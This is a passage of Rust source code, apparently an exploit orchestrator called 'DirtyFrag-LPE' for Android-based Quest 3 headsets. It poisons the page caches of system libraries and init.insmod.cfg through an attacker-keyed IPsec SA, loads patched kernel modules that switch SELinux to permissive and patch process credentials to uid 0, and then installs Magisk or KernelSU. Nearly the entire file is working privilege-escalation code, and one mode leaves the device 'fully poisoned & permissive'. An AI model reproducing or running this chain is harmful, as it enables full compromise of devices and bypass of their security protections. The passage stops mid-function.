// The DirtyFrag-LPE orchestrator — one flow selector, all devices. Port of orchestrate.py's
// run()/run_merged(); target.kernel.merged picks the chain. build_credmod/build_carrier/inject-stub
// are now direct in-process Rust calls (no clang, no subprocess).
#![allow(dead_code)]
use std::path::{Path, PathBuf};
use std::thread::sleep;
use std::time::Duration;

use crate::adb::{Adb, Stager, WaitShell, pick_device};
use crate::assets;
use crate::credmod::{build_carrier, build_cfg, build_credmod, build_credmod_ex, rename_module};
use crate::emit::{build_inject_stub, build_libas_stub, inject_restore_spec, libas_restore_spec};
use crate::log::*;
use crate::target::Target;

#[derive(Clone, Copy, PartialEq)]
pub enum Cleanup { Reboot, LeaveDisabled, Postex, AdbRoot, Ksud, NoRestore }

fn ms(m: u64) { sleep(Duration::from_millis(m)); }
fn secs(s: u64) { sleep(Duration::from_secs(s)); }

fn parse_ws(out: &str) -> Option<(u64, u64)> {
    let w = out.find("wrote=")?;
    let after = &out[w + 6..];
    let wn: String = after.chars().take_while(|c| c.is_ascii_digit()).collect();
    let s = out.find("skipped=")?;
    let after2 = &out[s + 8..];
    let sn: String = after2.chars().take_while(|c| c.is_ascii_digit()).collect();
    Some((wn.parse().ok()?, sn.parse().ok()?))
}

fn disable_phantom(adb: &Adb) {
    adb.sh("device_config put activity_manager max_phantom_processes 2147483647 2>/dev/null; \
            settings put global settings_enable_monitor_phantom_procs false 2>/dev/null; \
            device_config set_sync_disabled_for_tests persistent 2>/dev/null; true");
}

fn adbd_pid(adb: &Adb) -> Option<String> {
    let p = adb.sh("pidof adbd");
    p.split_whitespace().next().filter(|s| s.chars().all(|c| c.is_ascii_digit())).map(|s| s.to_string())
}

fn mod_name(device_path: &str) -> String {
    let base = Path::new(device_path).file_name().map(|s| s.to_string_lossy().into_owned()).unwrap_or_default();
    base.strip_suffix(".ko").unwrap_or(&base).replace('-', "_")
}

fn write_spec(workdir: &Path, tag: &str, spec: &[u8]) -> PathBuf {
    let p = workdir.join(format!("{}.spec", tag));
    std::fs::write(&p, spec).unwrap_or_else(|e| die(&format!("write spec: {}", e)));
    p
}

/// Poison one file's page cache via the on-device Writer (idempotent; retried).
fn poison(adb: &Adb, workdir: &Path, dev_path: &str, spec: &[u8], tag: &str) {
    let sp = write_spec(workdir, tag, spec);
    adb.push(&sp.to_string_lossy(), &format!("/data/local/tmp/{}.spec", tag));
    let total = (spec.len() / 5) as u64;
    let mut out = String::new();
    for attempt in 1..=8 {
        out = adb.sh(&format!("cd /data/local/tmp && CLASSPATH=e2e.dex app_process / q3.Writer {} /data/local/tmp/{}.spec", dev_path, tag));
        if let Some((w, s)) = parse_ws(&out) {
            if w + s == total { info(&format!("{}: wrote={} skipped={}{}", tag, w, s, if attempt > 1 { format!("  ({} tries)", attempt) } else { String::new() })); return; }
        }
        if attempt < 8 {
            let exc = out.lines().find(|l| l.contains("[!]") || l.contains("Exception") || l.contains("Error")).unwrap_or("").trim();
            warn(&format!("{}: writer incomplete (attempt {}/8) — retrying  [{}]", tag, attempt, &exc.chars().take(200).collect::<String>()));
            secs(2);
        }
    }
    die(&format!("{} poison failed: ...{}", tag, &out.chars().rev().take(160).collect::<String>().chars().rev().collect::<String>()));
}

/// One Writer invocation for several files.
fn poison_batch(adb: &Adb, workdir: &Path, items: &[(String, Vec<u8>, String)]) {
    let mut args = String::new();
    let mut total = 0u64;
    let mut tags = Vec::new();
    for (dev_path, spec, tag) in items {
        let sp = write_spec(workdir, tag, spec);
        adb.push(&sp.to_string_lossy(), &format!("/data/local/tmp/{}.spec", tag));
        args.push_str(&format!("{} /data/local/tmp/{}.spec ", dev_path, tag));
        total += (spec.len() / 5) as u64;
        tags.push(tag.clone());
    }
    let mut out = String::new();
    for attempt in 1..=8 {
        out = adb.sh(&format!("cd /data/local/tmp && CLASSPATH=e2e.dex app_process / q3.Writer {}", args.trim()));
        if let Some((w, s)) = parse_ws(&out) {
            if w + s == total { info(&format!("{}: wrote={} skipped={}{}", tags.join("+"), w, s, if attempt > 1 { format!("  ({} tries)", attempt) } else { String::new() })); return; }
        }
        if attempt < 8 {
            let exc = out.lines().find(|l| l.contains("[!]") || l.contains("Exception") || l.contains("Error")).unwrap_or("").trim();
            warn(&format!("batch writer incomplete (attempt {}/8) — retrying  [{}]", attempt, &exc.chars().take(200).collect::<String>()));
            secs(2);
        }
    }
    die(&format!("batch poison failed: ...{}", &out.chars().rev().take(160).collect::<String>().chars().rev().collect::<String>()));
}

/// Poison one or more files via the NATIVE dfpoison binary (no JVM), reusing the Stager's live SA.
/// items = [(device_path, spec, tag), ...]. Idempotent + retried like poison_batch.
fn dfpoison_job(adb: &Adb, workdir: &Path, port: u16, spi: u32, keymat: u8, items: &[(String, Vec<u8>, String)]) {
    let mut args = format!("/data/local/tmp/dfpoison {} 0x{:x} 0x{:x}", port, spi, keymat);
    let mut total = 0u64;
    let mut tags = Vec::new();
    for (dev, spec, tag) in items {
        let sp = write_spec(workdir, tag, spec);
        adb.push(&sp.to_string_lossy(), &format!("/data/local/tmp/{}.spec", tag));
        args.push_str(&format!(" {} /data/local/tmp/{}.spec", dev, tag));
        total += (spec.len() / 5) as u64;
        tags.push(tag.clone());
    }
    let mut out = String::new();
    for attempt in 1..=8 {
        out = adb.sh(&args);
        if let Some((w, s)) = parse_ws(&out) {
            if w + s == total { info(&format!("{}: wrote={} skipped={}{}", tags.join("+"), w, s, if attempt > 1 { format!("  ({} tries)", attempt) } else { String::new() })); return; }
        }
        if attempt < 8 { warn(&format!("dfpoison incomplete (attempt {}/8) — retrying  [{}]", attempt, out.lines().last().unwrap_or("").trim())); secs(2); }
    }
    die(&format!("dfpoison failed: ...{}", &out.chars().rev().take(160).collect::<String>().chars().rev().collect::<String>()));
}

// deltas + struct offsets from the target
fn deltas(t: &Target) -> (i64, i64, i64, i64) {
    (t.hx(&["kernel", "delta_selinux_from_anchor"]),
     t.hx(&["kernel", "delta_findvpid_from_anchor"]),
     t.hx(&["kernel", "delta_pidtask_from_anchor"]),
     t.hx(&["kernel", "delta_ssuse_from_anchor"]))
}

/// Build a diff-patched cred carrier for `pid` from the target's carrier params.
fn build_cred(t: &Target, carrier_bytes: Vec<u8>, pid: i64, ctx: bool) -> (Vec<u8>, String) {
    let (dsel, dfv, dpt, dssuse) = deltas(t);
    let enf = t.hx_or(&["kernel", "enforcing_off"], 0) as u32;
    let cred = t.hx_or(&["kernel", "cred_off"], 0x778) as u32;
    let csec = if ctx {
        Some(t.hx_opt(&["kernel", "cred_security_off"]).unwrap_or_else(|| die("--adb-root needs kernel.cred_security_off in the target JSON")) as u32)
    } else { None };
    build_credmod(carrier_bytes, dsel, dfv, dpt, pid, dssuse, enf, cred, csec).unwrap_or_else(|e| die(&format!("build_credmod failed: {}", e)))
}

fn read_local(p: &Path) -> Vec<u8> { std::fs::read(p).unwrap_or_else(|e| die(&format!("read {}: {}", p.display(), e))) }

fn inj_dev_path(t: &Target) -> String { t.s(&[t.inj_key(), "device_path"]) }

fn push_bytes(adb: &Adb, workdir: &Path, name: &str, bytes: &[u8], remote: &str) {
    let p = workdir.join(name);
    std::fs::write(&p, bytes).unwrap();
    adb.push(&p.to_string_lossy(), remote);
}

// ============================== two-carrier flow (Quest 3 / 3S 5.10 non-merged) ==============================
pub fn run(t: &Target, device_override: Option<&str>, cleanup: Cleanup, verify_root: bool, settle_ms: u64, skip_magisk: bool, local: bool, ksud: Option<&str>) {
    if t.merged() { return run_merged(t, device_override, cleanup, verify_root, settle_ms, skip_magisk, local, ksud); }
    let workdir = make_workdir(local);
    banner(&format!("DIRTYFRAG-LPE   target: {}{}", t.s(&["name"]), if local { "  (on-device / --local)" } else { "" }));
    info(&t.s(&["description"]));

    let (serial, adb) = if local { ("local".to_string(), Adb::new_local()) }
                        else { let s = pick_device(&t.s(&["device", "build_incremental"]), device_override); (s.clone(), Adb::new(&s)) };
    step("Preflight");
    let dev_build = adb.getprop("ro.build.version.incremental");
    let msg = format!("device {}  build {}", serial, dev_build);
    if dev_build == t.s(&["device", "build_incremental"]) { ok(&msg); } else { warn(&msg); }
    let before = adb.sh("getenforce");
    info(&format!("uid={}  getenforce={}", adb.sh("id -u"), before));
    if before != "Enforcing" { warn(&format!("SELinux already {} (expected Enforcing)", before)); }

    // Trampoline targets: push auto_root.sh + all spec files, run entirely on-device.
    // Running from PC via adb shell causes pty corruption from trampoline fork() children.
    if t.opt(&["trampoline"]).is_some() && cleanup == Cleanup::AdbRoot {
        return run_trampoline_ondevice(t, &adb, &workdir, &serial);
    }
    let dex = assets::write_to(&workdir, "e2e.dex", assets::E2E_DEX);
    adb.push(&dex.to_string_lossy(), "/data/local/tmp/e2e.dex");
    let dfp = assets::write_to(&workdir, "dfpoison", assets::DFPOISON);
    adb.push(&dfp.to_string_lossy(), "/data/local/tmp/dfpoison");
    adb.sh("chmod 755 /data/local/tmp/dfpoison");
    ok("pushed e2e.dex + dfpoison");
    disable_phantom(&adb);

    banner("BUILD  (host)");
    step("Carrier .ko  (52-byte diff-injection, enforcing=0)");
    let carrier_cur = read_local(&t.local_path(&["carrier", "local_ko"]));
    let carrier_want = build_carrier(carrier_cur.clone(), t.hx(&["carrier", "anchor_reloc_off"]) as u64,
        t.hx(&["kernel", "delta_selinux_from_anchor"]) as u32).unwrap_or_else(|e| die(&e));
    let ndiff = carrier_want.iter().zip(&carrier_cur).filter(|(a, b)| a != b).count();
    ok(&format!("carrier_patched.ko  ({} diff bytes, anchor={}, delta={})", ndiff, t.s(&["kernel", "anchor_symbol"]), t.s(&["kernel", "delta_selinux_from_anchor"])));
    let modprobe_kill = t.hx_opt(&["cfg", "modprobe_kill_off"]).map(|v| v as usize);
    step(&format!("init.insmod.cfg  (+insmod line{})", if modprobe_kill.is_some() { ", modprobe killed" } else { ", modprobe kept" }));
    let cfg_orig = read_local(&t.local_path(&["cfg", "local_cfg"]));
    let (cfg_cur, cfg_want) = build_cfg(cfg_orig, &t.s(&["carrier", "device_path"]), t.hx(&["cfg", "inject_off"]) as usize, t.hx(&["cfg", "inject_len"]) as usize, modprobe_kill).unwrap_or_else(|e| die(&e));
    ok(&format!("cfg patched  ({} diff bytes)", cfg_want.iter().zip(&cfg_cur).filter(|(a, b)| a != b).count()));

    banner("STAGE  (shell: Dirty-Frag SA)");
    let mut stager = Stager::new(&serial, local);
    step(&format!("Staging attacker-keyed AES-GCM ESP SA ({})", t.s(&["dirtyfrag", "sa_spi"])));
    let port = stager.start().unwrap_or_else(|| die("stager failed (stale SA? reboot to clear xfrm)"));
    ok(&format!("SA live, encap port {}  (held by background stager)", port));

    let spi = t.hx(&["dirtyfrag", "sa_spi"]) as u32;
    let kmb = t.hx(&["dirtyfrag", "keymat_base"]) as u8;
    let ik = t.inj_key();
    let mut eva_stub_len = 0usize;
    let mut orig_las: Vec<u8> = Vec::new();

    banner("POISON  (shell -> page caches)");
    if t.opt(&["trampoline"]).is_some() {
        // Trampoline approach: libc cave/rela + embedded payload in libsdsprpc.so.
        // Payload runs from WiFi HAL context (fork child) → reads carrier.ko + sends DirtyFrag packets.
        step("trampoline: libc caves + embedded payload + libas + cfg");
        let libc_path = t.s(&["trampoline", "libc_path"]);
        let sdsprpc_path = inj_dev_path(t);
        let libas_path = t.s(&["libandroid_servers", "device_path"]);
        let cfg_dev_path = t.s(&["cfg", "device_path"]);
        let caves_spec = read_local(&t.local_path(&["trampoline", "caves_spec"]));
        let rela_spec = read_local(&t.local_path(&["trampoline", "rela_spec"]));
        let emb_spec = read_local(&t.local_path(&["trampoline", "emb_spec"]));
        let libas_sp = read_local(&t.local_path(&["trampoline", "libas_spec"]));
        let cfg_sp = read_local(&t.local_path(&["trampoline", "cfg_spec"]));
        // Build port spec: 5 ASCII digits at PORT_BASE
        let port_base = t.hx(&["trampoline", "port_base"]) as u32;
        let port_str = format!("{:05}", port);
        let mut port_spec = Vec::new();
        for (i, b) in port_str.bytes().enumerate() {
            port_spec.extend_from_slice(&(port_base + i as u32).to_le_bytes());
            port_spec.push(b);
        }
        // Combine emb + port into one spec for libsdsprpc
        let mut emb_port = emb_spec.clone();
        emb_port.extend_from_slice(&port_spec);
        info(&format!("caves {}B, emb+port {}B, libas {}B, cfg {}B, rela {}B",
            caves_spec.len()/5, emb_port.len()/5, libas_sp.len()/5, cfg_sp.len()/5, rela_spec.len()/5));
        dfpoison_job(&adb, &workdir, port, spi, kmb, &[
            (libc_path.clone(), caves_spec, "caves".into()),
            (sdsprpc_path, emb_port, "emb".into()),
            (libas_path, libas_sp, "libas".into()),
            (cfg_dev_path, cfg_sp, "cfg".into()),
            (libc_path, rela_spec, "rela".into())]);
    } else {
        step("inject-lib + libandroid stubs  (native dfpoison, one SA, 2 files)");
        let (eva_raw, eva_spec, cnts) = build_inject_stub(spi, kmb, port,
            t.hx(&[ik, "stub_gap_off"]) as u64, t.hx(&[ik, "stub_gap_size"]) as usize,
            t.hx(&[ik, "orig_ctor_off"]) as u64, t.hx(&[ik, "init_array_off"]) as u64,
            &[(t.s(&["carrier", "device_path"]), carrier_cur.clone(), carrier_want.clone()),
              (t.s(&["cfg", "device_path"]), cfg_cur.clone(), cfg_want.clone())],
            t.bool_or(&["carrier", "hold_loop"], false))
            .unwrap_or_else(|e| die(&e));
        eva_stub_len = eva_raw.len();
        let (las_raw, las_spec) = build_libas_stub(&t.s(&["property_socket"]), &t.s(&["services", "tracking"]),
            t.hx(&["libandroid_servers", "dump_off"]) as u64, t.hx(&["libandroid_servers", "dump_size"]) as usize).unwrap_or_else(|e| die(&e));
        if matches!(cleanup, Cleanup::Postex | Cleanup::Ksud | Cleanup::LeaveDisabled | Cleanup::Reboot) {
            orig_las = adb.read_region(&t.s(&["libandroid_servers", "device_path"]), t.hx(&["libandroid_servers", "dump_off"]) as u64, las_raw.len());
        }
    }

    banner("TRIGGER  (shell)");
    let tsvc = t.s(&["services", "tracking"]);
    let isvc = t.s(&["services", "insmod_sh"]);
    if t.opt(&["trampoline"]).is_some() {
        // Trampoline targets run the ENTIRE exploit on-device (auto_root.sh).
        // Running from PC via adb shell causes pty corruption from trampoline fork() children.
        step("on-device auto_root.sh (Phase 1: Permissive)");
        adb.sh("rm -f /data/local/tmp/_root_result.txt");
        adb.sh("nohup sh -c 'sh /data/local/tmp/auto_root.sh adbd_phase1 > /data/local/tmp/_root_result.txt 2>&1' >/dev/null 2>&1 &");
        let mut result = String::new();
        for _ in 0..60 {
            ms(500);
            result = adb.sh("cat /data/local/tmp/_root_result.txt 2>/dev/null");
            if result.contains("Permissive") || result.contains("FAIL") { break; }
        }
        info(&format!("device: {}", result.lines().last().unwrap_or("")));
    } else {
        step(&format!("dumpsys input  ->  system_server restarts {}  ->  ctor poisons carrier + cfg", tsvc));
        let pid0 = adb.sh(&format!("pidof {}", tsvc));
        let las_path = t.s(&["libandroid_servers", "device_path"]);
        let las_page = t.hx(&["libandroid_servers", "dump_off"]) / 4096;
        let inj_path = inj_dev_path(t);
        let inj_page = t.hx(&[ik, "stub_gap_off"]) / 4096;
        let inj_init_page = t.hx(&[ik, "init_array_off"]) / 4096;
        let extra_dd = if inj_init_page != inj_page {
            format!("dd if={inj} bs=4096 skip={iip} count=1 of=/dev/null 2>/dev/null;", inj=inj_path, iip=inj_init_page)
        } else { String::new() };
        adb.sh(&format!(
            "(for i in $(seq 1 25);do dd if={las} bs=4096 skip={lp} count=1 of=/dev/null 2>/dev/null;\
             dd if={inj} bs=4096 skip={ip} count=1 of=/dev/null 2>/dev/null;{extra}sleep 0.2;done)& \
             H=$!;dumpsys input >/dev/null 2>&1;kill $H 2>/dev/null;wait $H 2>/dev/null",
            las=las_path, lp=las_page, inj=inj_path, ip=inj_page, extra=extra_dd));
        let mut pid1 = pid0.clone();
        for _ in 0..180 { ms(100); pid1 = adb.sh(&format!("pidof {}", tsvc)); if !pid1.is_empty() && pid1 != pid0 { break; } }
        if pid1 == pid0 || pid1.is_empty() { stager.stop(); die(&format!("{} did not restart (pid still {}) — dump stub not hit", tsvc, pid0)); }
        ok(&format!("{} restarted  pid {} -> {}", tsvc, pid0, pid1));
        info(&format!("settling {}ms for the ctor's carrier/cfg poison to complete", settle_ms));
        ms(settle_ms);
        step(&format!("setprop ctl.start {}  ->  init finit_modules the poisoned carrier", isvc));
        adb.sh(&format!("setprop ctl.start {}", isvc));
    }

    banner("VERIFY");
    let mut after = String::new();
    for _ in 0..64 { ms(100); after = adb.sh("getenforce"); if after == "Permissive" { break; } }
    if after == "Permissive" {
        win(&format!("SELinux {} -> {}   (from uid={} shell, zero root)", before, after, adb.sh("id -u")));
        if verify_root { info(&format!("module: {}", { let m = adb.su(&format!("lsmod | grep {}", mod_name(&t.s(&["carrier", "device_path"])))); if m.is_empty() { "(not listed)".into() } else { m } })); }
    } else {
        err(&format!("getenforce={} (expected Permissive) — chain did not complete", after));
    }
    // adb-root's cfg poison also uses dfpoison against the Stager's SA, so keep it alive until then.
    let adb_root = cleanup == Cleanup::AdbRoot;
    if !adb_root { stager.stop(); ok("stager stopped (SA reaped)"); }

    match cleanup {
        Cleanup::Reboot => {
            banner("RESTORE  (reboot)");
            step("setenforce 1; rmmod; reboot (clears all page-cache poison + xfrm)");
            adb.su(&format!("setenforce 1; rmmod {}", mod_name(&t.s(&["carrier", "device_path"]))));
            adb.reboot(); adb.wait_for_device();
            for _ in 0..40 { if adb.getprop("sys.boot_completed") == "1" { break; } secs(3); }
            let ge = adb.sh("getenforce");
            if ge == "Enforcing" { ok(&format!("post-reboot getenforce={}", ge)); } else { warn(&format!("post-reboot getenforce={}", ge)); }
        }
        Cleanup::LeaveDisabled => {
            banner("CLEANUP  (leave SELinux disabled, no reboot)");
            step("Revert the code-injection poisons via shell (no root, no reboot)");
            poison(&adb, &workdir, &inj_dev_path(t), &inject_restore_spec(t.hx(&[ik, "stub_gap_off"]) as u64, t.hx(&[ik, "init_array_off"]) as u64, t.hx(&[ik, "orig_ctor_off"]) as u64, eva_stub_len), "inject_restore");
            info("inject-lib: init_array[0] -> orig ctor, stub gap zeroed");
            if !orig_las.is_empty() {
                poison(&adb, &workdir, &t.s(&["libandroid_servers", "device_path"]), &libas_restore_spec(t.hx(&["libandroid_servers", "dump_off"]) as u64, &orig_las), "libas_restore");
                info("libandroid_servers::dump restored");
            }
            let ge = adb.sh("getenforce");
            if ge == "Permissive" { win(&format!("getenforce={}  — code poisons reverted, NO reboot", ge)); } else { warn(&format!("getenforce={}", ge)); }
            warn("residue (benign, needs root/reboot): carrier/cfg page-cache poison + loaded module");
            info("READY FOR POST-EX: run with --postex");
        }
        Cleanup::Postex | Cleanup::Ksud => run_root_twocarrier(t, &adb, &workdir, ik, eva_stub_len, &orig_las, skip_magisk, ksud),
        Cleanup::AdbRoot => { run_adbroot_twocarrier(t, &adb, &workdir, port, spi, kmb); stager.stop(); ok("stager stopped (SA reaped)"); }
        Cleanup::NoRestore => { stager.stop(); warn("--no-restore: device left fully poisoned & permissive"); }
    }
}

/// Trampoline targets: push FINAL_WORKING files and run auto_root.sh entirely on-device.
fn run_trampoline_ondevice(t: &Target, adb: &Adb, workdir: &Path, _serial: &str) {
    banner("ON-DEVICE ROOT  (auto_root.sh)");
    step("pushing 12 files to /data/local/tmp/");
    let base = t.local_path(&["trampoline", "caves_spec"]);
    let dir = base.parent().unwrap();
    let files = ["auto_root.sh", "ivm_writer", "save_stock", "Stager.jar", "iv_table_256.bin",
        "spec_ivm_emb.bin", "spec_libas.bin", "spec_libc_caves.bin", "spec_libc_rela.bin",
        "spec_cred2.bin", "cfg_records.bin", "cfg_records_vudc.bin", "ko_records.bin"];
    for f in &files {
        let src = dir.join(f);
        if src.exists() {
            adb.push(&src.to_string_lossy(), &format!("/data/local/tmp/{}", f));
        }
    }
    adb.sh("chmod 755 /data/local/tmp/auto_root.sh /data/local/tmp/ivm_writer /data/local/tmp/save_stock");
    ok(&format!("{} files pushed", files.len()));

    step("running auto_root.sh");
    let out = adb.sh("sh /data/local/tmp/auto_root.sh");
    if out.contains("ROOT OK") {
        win("root succeeded");
    } else {
        info("adb returned early — waiting 10s for on-device script to finish...");
        ms(10000);
    }
    let ge = adb.sh("getenforce");
    let uid = adb.sh("id -u");
    if uid.trim() == "0" && ge == "Permissive" { win(&format!("Permissive + uid=0")); }
    else if ge == "Permissive" { ok(&format!("Permissive, uid={}", uid.trim())); }
    else { err(&format!("getenforce={} uid={}", ge, uid.trim())); }
    warn("residue (needs reboot): page-cache poison + loaded modules");
}

fn run_root_twocarrier(t: &Target, adb: &Adb, workdir: &Path, ik: &str, eva_stub_len: usize, orig_las: &[u8], skip_magisk: bool, ksud: Option<&str>) {
    banner(if ksud.is_some() { "KERNELSU  (root shell -> ksud late-load)" } else { "POST-EX  (root via insmod_sh -> Magisk)" });
    if adb.sh("getenforce") != "Permissive" { die("not permissive — base chain failed; aborting root action"); }
    step("Reverting code-injection poisons (inject-lib/libandroid) via shell");
    poison(adb, workdir, &inj_dev_path(t), &inject_restore_spec(t.hx(&[ik, "stub_gap_off"]) as u64, t.hx(&[ik, "init_array_off"]) as u64, t.hx(&[ik, "orig_ctor_off"]) as u64, eva_stub_len), "inject_restore");
    if !orig_las.is_empty() {
        poison(adb, workdir, &t.s(&["libandroid_servers", "device_path"]), &libas_restore_spec(t.hx(&["libandroid_servers", "dump_off"]) as u64, orig_las), "libas_restore");
    }
    step("Launching waiting shell (to be cred-patched to uid 0)");
    let mut cmods = Vec::new();
    for c in ["cred_carrier", "carrier"] { if t.has(&[c]) { let m = mod_name(&t.s(&[c, "device_path"])); if !cmods.contains(&m) { cmods.push(m); } } }
    let mut wsh = WaitShell::new(&adb.serial, adb.local, skip_magisk, &cmods.join(" "), ksud);
    let pid = wsh.start().unwrap_or_else(|| die("waiting shell failed"));
    ok(&format!("waiting shell pid {}", pid));
    step("Diff-patching cred carrier (usbip-vudc: enforcing=0 + cred-patch, anchor-relative)");
    let cc = read_local(&t.local_path(&["cred_carrier", "local_ko"]));
    let (credko, cmsg) = build_cred(t, cc, pid, false);
    info(&cmsg);
    push_bytes(adb, workdir, "uv.ko", &credko, "/data/local/tmp/uv.ko");
    if ksud.is_none() { stage_postex_assets(adb, workdir); }
    step("Poisoning init.insmod.cfg -> insmod uv.ko (shell, permissive)");
    poison_cfg_direct(t, adb, workdir, "/data/local/tmp/uv.ko");
    step("ctl.start insmod_sh -> loads uv.ko -> cred-patches the waiting shell to root");
    adb.sh(&format!("setprop ctl.start {}", t.s(&["services", "insmod_sh"])));
    let mut rooted = false; let mut uline = String::new();
    for _ in 0..20 { secs(1); uline = adb.sh(&format!("grep -m1 Uid /proc/{}/status 2>/dev/null", pid)); if uline.split_whitespace().nth(1) == Some("0") { rooted = true; break; } }
    if !rooted { wsh.stop(); die(&format!("waiting shell not rooted (uv.ko load failed?) — {}", if uline.is_empty() { "no Uid line".into() } else { uline })); }
    ok(&format!("waiting shell {} cred-patched -> uid 0", pid));
    if ksud.is_some() { run_ksud(adb, &mut wsh); return; }
    step("Releasing rooted shell -> postex.sh (drop_caches, rmmod, Magisk, setenforce 1)");
    wsh.release();
    for _ in 0..90 { if adb.sh("[ -f /data/local/tmp/postex_done ] && echo y") == "y" { break; } secs(2); }
    wsh.stop();
    banner("POST-EX RESULT");
    let logtxt = adb.sh("cat /data/local/tmp/postex.log 2>/dev/null");
    println!("{}", if logtxt.is_empty() { "(no log)".into() } else { logtxt });
    let ge = adb.sh("getenforce");
    if ge == "Enforcing" { win(&format!("final getenforce={}  (Magisk policy live if Enforcing)", ge)); } else { warn(&format!("final getenforce={}", ge)); }
}

fn run_ksud(adb: &Adb, wsh: &mut WaitShell) {
    step("Releasing rooted shell -> ksud late-load --kmi quest3su");
    wsh.release();
    let mut status = String::new();
    for _ in 0..90 {
        status = adb.sh("cat /data/local/tmp/ksud_done 2>/dev/null");
        if !status.is_empty() { break; }
        secs(2);
    }
    wsh.stop();
    let output = adb.sh("cat /data/local/tmp/ksud.log 2>/dev/null");
    if !output.is_empty() { println!("{}", output); }
    if status == "0" { win("ksud late-load completed"); }
    else if status.is_empty() { die("ksud late-load did not complete within 180 seconds"); }
    else { die(&format!("ksud late-load exited with status {}", status)); }
}

fn run_adbroot_twocarrier(t: &Target, adb: &Adb, workdir: &Path, port: u16, spi: u32, keymat: u8) {
    banner("ADB-ROOT  (cred-patch adbd -> root adb shells, no Magisk)");
    if adb.sh("getenforce") != "Permissive" { die("not permissive — base chain failed; aborting adb-root"); }
    let pid = adbd_pid(adb).unwrap_or_else(|| die("could not find adbd pid"));

    if t.opt(&["trampoline", "cred_spec"]).is_some() {
        // BL-decode cred_patch: pre-built spec with runtime PID patch
        step(&format!("BL-decode cred-patch -> adbd pid {} + uid0 + caps", pid));
        let cred_spec = read_local(&t.local_path(&["trampoline", "cred_spec"]));
        let cred_cfg = read_local(&t.local_path(&["trampoline", "cred_cfg_spec"]));
        let pid_off = t.hx(&["trampoline", "pid_off"]) as u32;
        let pid_val: u32 = pid.parse().unwrap_or(0);
        let movz = 0x52800000u32 | (pid_val << 5);
        let mut pid_spec = Vec::new();
        for i in 0u32..4 {
            pid_spec.extend_from_slice(&(pid_off + i).to_le_bytes());
            pid_spec.push(((movz >> (i * 8)) & 0xFF) as u8);
        }
        let vudc_path = t.s(&["cred_carrier", "device_path"]);
        let cfg_path2 = t.s(&["cfg", "device_path"]);
        let isvc = t.s(&["services", "insmod_sh"]);
        let mut combined_cred = cred_spec;
        combined_cred.extend_from_slice(&pid_spec);
        // Append modprobe kill to cfg spec (page cache may have evicted Phase 1's '#')
        let mut cfg_cred2 = cred_cfg;
        if let Some(mk) = t.hx_opt(&["cfg", "modprobe_kill_off"]) {
            cfg_cred2.extend_from_slice(&(mk as u32).to_le_bytes());
            cfg_cred2.push(b'#');
        }
        info(&format!("cred {}+4 records, cfg {} records, pid={}", (combined_cred.len()-20)/5, cfg_cred2.len()/5, pid));
        dfpoison_job(adb, workdir, port, spi, keymat, &[
            (vudc_path.clone(), combined_cred, "cred".into()),
            (cfg_path2.clone(), cfg_cred2, "cfg_cred".into())]);
        step("ctl.start insmod_sh -> loads vudc.ko -> cred-patch adbd");
        // Page keeper for vudc pages + cfg, insmod, verify — all in one shell
        adb.sh(&format!(
            "while true;do \
             dd if={vudc} bs=4096 skip=4 count=1 of=/dev/null 2>/dev/null;\
             dd if={vudc} bs=4096 skip=9 count=1 of=/dev/null 2>/dev/null;\
             cat {cfg} >/dev/null 2>&1;\
             sleep 0.2;done & K=$!;\
             setprop ctl.start {isvc};\
             i=0;while [ $i -lt 30 ];do sleep 0.3;\
             U=$(grep -m1 Uid /proc/{pid}/status 2>/dev/null|awk '{{print $2}}');\
             [ \"$U\" = \"0\" ]&&break;i=$((i+1));done;\
             kill $K 2>/dev/null;echo uid=$U",
            vudc=vudc_path, cfg=cfg_path2, isvc=isvc, pid=pid));
    } else {
        let cc = read_local(&t.local_path(&["cred_carrier", "local_ko"]));
        step(&format!("Cred carrier (usbip-vudc) -> adbd pid {} + uid0 + caps + kernel ctx", pid));
        let (credko, cmsg) = build_cred(t, cc, pid.parse().unwrap_or(0), true);
        info(&cmsg);
        push_bytes(adb, workdir, "uv.ko", &credko, "/data/local/tmp/uv.ko");
        step("Poisoning init.insmod.cfg -> insmod uv.ko (native dfpoison, Stager SA)");
        let cfg_spec = cfg_pe_spec(t, "/data/local/tmp/uv.ko");
        dfpoison_job(adb, workdir, port, spi, keymat, &[(t.s(&["cfg", "device_path"]), cfg_spec, "cfg_pe".into())]);
        step("ctl.start insmod_sh -> loads uv.ko -> cred-patch adbd");
        adb.sh(&format!("setprop ctl.start {}", t.s(&["services", "insmod_sh"])));
    }

    let mut rooted = false;
    for _ in 0..120 {
        ms(100);
        let uline = adb.sh(&format!("grep -m1 Uid /proc/{}/status 2>/dev/null", pid));
        if uline.split_whitespace().nth(1) == Some("0") { rooted = true; break; }
    }
    if !rooted { die("adbd not cred-patched (uv.ko load failed?)"); }
    win(&format!("adbd (pid {}) cred-patched -> NEW adb shells are uid 0 + all caps + kernel context", pid));
    // Verify root by opening a new adb shell (must happen BEFORE stager.stop which drops transport)
    let verify_id = adb.sh("id -u");
    if verify_id.trim() == "0" {
        ok("verified: new adb shell is uid=0");
    } else {
        warn(&format!("new shell returned uid={} (adbd may have restarted)", verify_id.trim()));
    }
    warn("residue (needs reboot): carrier/cfg page-cache poison + loaded modules (exit neutralized, rmmod-safe)");
}

/// Build the cfg page-cache poison spec over the whole inject region for an insmod line -> insmod_path.
fn cfg_pe_spec(t: &Target, insmod_path: &str) -> Vec<u8> {
    let cfg_orig = read_local(&t.local_path(&["cfg", "local_cfg"]));
    let modprobe_kill = t.hx_opt(&["cfg", "modprobe_kill_off"]).map(|v| v as usize);
    let (_c, cfg_want) = build_cfg(cfg_orig, insmod_path, t.hx(&["cfg", "inject_off"]) as usize, t.hx(&["cfg", "inject_len"]) as usize, modprobe_kill).unwrap_or_else(|e| die(&e));
    let off = t.hx(&["cfg", "inject_off"]) as usize; let ln = t.hx(&["cfg", "inject_len"]) as usize;
    let mut spec = Vec::new();
    for i in off..off + ln { spec.extend_from_slice(&(i as u32).to_le_bytes()); spec.push(cfg_want[i]); }
    spec
}

/// shell-direct cfg poison via the Java Writer (used by --postex, off the hot path).
fn poison_cfg_direct(t: &Target, adb: &Adb, workdir: &Path, insmod_path: &str) {
    poison(adb, workdir, &t.s(&["cfg", "device_path"]), &cfg_pe_spec(t, insmod_path), "cfg_pe");
}

fn stage_postex_assets(adb: &Adb, workdir: &Path) {
    step("Staging post-ex assets (postex.sh, singularity_magisk.sh, singularity-Magisk.apk)");
    let p = assets::write_to(workdir, "postex.sh", assets::POSTEX_SH);
    adb.push(&p.to_string_lossy(), "/data/local/tmp/postex.sh");
